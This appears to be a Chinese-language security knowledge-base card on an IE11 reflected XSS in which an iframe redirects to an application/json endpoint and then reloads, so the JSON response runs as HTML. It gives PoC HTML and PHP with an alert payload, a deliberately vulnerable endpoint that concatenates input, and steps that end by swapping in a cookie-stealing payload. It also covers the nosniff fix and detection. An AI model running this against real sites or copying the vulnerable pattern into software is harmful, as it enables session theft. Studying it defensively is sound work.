---
id: web-generic-xss-ie-json-content-type-iframe-reload-sniff
title: 'application/json 反射点的 IE 处理：iframe 经 Location 跳转落到 JSON 端点后再 location.reload()，IE11 把 JSON 响应按 HTML 解析执行；修复为 X-Content-Type-Options: nosniff'
type: scenario
domain: web
path: web/generic/xss
technique: ie-application-json-iframe-reload-content-sniff-xss
tags:
- xss
- ie
- application-json
- iframe
- reload
- mime-sniffing
- content-type
- reflected-xss
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:00:37+08:00'
  notes: 已对照原文核对：application/json 回显、iframe + location.reload() 的 3.html/3.php 复现与 nosniff 修复均与原文一致；原文未展开机制，卡片已标低置信
url: /docs/web/generic/xss/web-generic-xss-ie-json-content-type-iframe-reload-sniff/
draft: false
kb_aliases:
- application/json XSS
- JSON 响应 XSS IE
- iframe reload JSON sniff
- json content-type xss
- IE json bug
---

## 一句话结论

反射点把输入原样拼进 JSON 字符串（响应 `Content-Type: application/json;charset=utf-8`、`X-XSS-Protection: 0`）时，常规认知是浏览器不会把 JSON 当 HTML 渲染；原文在 IE11 下用 iframe + `location.reload()` 复现：iframe 先经一个 `Location` 跳转落到带 payload 的 JSON 端点，再对 iframe 的 `location` 调 `reload()`，IE 就把这份 JSON 响应按 HTML 解析执行（原文称为 IE 的一个 bug，只给了复现代码）；修复是给 JSON 响应加 `X-Content-Type-Options: nosniff`。

## 原理

- **回显点**：`header("Content-Type:application/json;charset=utf-8"); header("X-XSS-Protection: 0"); echo '{"errno":0,"error":"","data":{"user":{"id":"2",...,"intro":"'.$_GET["value"].'",...}}}';`——`value` 原样拼进 JSON 字符串，无 `"`/`\`/`<` 转义。
- **常规**：浏览器不把 `application/json` 响应按 HTML 渲染，因此 `<img ...>` 不执行。
- **原文利用（IE bug）**：`3.html` 里 `<iframe id=x src=3.php></iframe>`，然后脚本 `x.location.reload()`；`3.php` 只做 `header("location: http://target/xss3333.php?value=%3Cimg%20src=x%20onerror=alert(document.domain)%3E")`。iframe 经跳转落到 JSON 端点后，再对 iframe 的 location 调 `reload()`——IE11 在这一步把 JSON 响应按 HTML 解析并执行了 `onerror`。
- **原文未展开该 bug 的内部原因**（只引了参考文章），但修复明确：JSON 响应加 `X-Content-Type-Options: nosniff`，即可阻断。

## 触发条件

- 反射点响应 `Content-Type: application/json`（或其它非 HTML 类型），且响应体把用户输入原样拼进 JSON 串。
- 目标浏览器为受该 bug 影响的 IE（原文 IE11）。
- 攻击者能构造 iframe 跳转 + reload 的页面（原文 3.html + 3.php）。
- 该响应没有 `X-Content-Type-Options: nosniff`。

## 利用步骤

1. 找把输入拼进 JSON 响应体的端点（`Content-Type: application/json`）。
2. 做攻击页：`3.html` 用 iframe 指向做 `Location` 跳转的 `3.php`，脚本调 `x.location.reload()`。
3. 用 IE11 打开 3.html，看是否弹窗 `alert(document.domain)`。
4. 加上 `X-Content-Type-Options: nosniff` 后再试，确认被防住。
5. 换成窃取 Cookie 的实际载荷。

## PoC

```html
<!-- 3.html -->
<meta charset=utf-8>
<iframe id=x src=3.php></iframe>
<script>
x.location.reload();
</script>
```

```php
<?php // 3.php：只做跳转，把 payload 带进 JSON 端点
header("location: http://target.example/xss3333.php?value=%3Cimg%20src=x%20onerror=alert(document.domain)%3E");
```

```php
<?php // JSON 反射端点（示意，字段省略）
header("Content-Type:application/json;charset=utf-8");
header("X-XSS-Protection: 0");
echo '{"errno":0,"error":"","data":{"user":{"id":"2","intro":"'.$_GET["value"].'","user_uuid":"..."}}}';
```

## 变体与关联

- 变体：其它非 HTML 类型的 JSON/XHR 回显点能否在旧 IE 中被“重载后”按 HTML 解析，按环境实测；统一防护是 nosniff。
- 相关：`[[web-generic-xss-content-sniff-first-byte-magic-mime]]`（服务端按首字节嗅探）、`[[web-generic-xss-ie-mime-sniff-octet-stream-html]]`（IE 嗅探 octet-stream）、`[[web-generic-xss-csrf-token-error-reflection-admin-bot-same-origin-token-extract]]`（JSON 错误串 + text/html 的反射）。
- 边界：现代浏览器不会把 application/json 当 HTML；原文未给机制细节，属低置信线索，复现需 IE 环境。

## 检测与防御

- 修复：JSON 响应统一加 `X-Content-Type-Options: nosniff`；用 `json_encode` 输出而不是字符串拼接（尖括号/引号会被转义）；不要把 `Content-Type` 设为 JSON 又把内容当 HTML 输出。
- 检测：`Content-Type` 为 JSON 但响应体含未转义的 `<`、`>`；异常 iframe reload 模式。
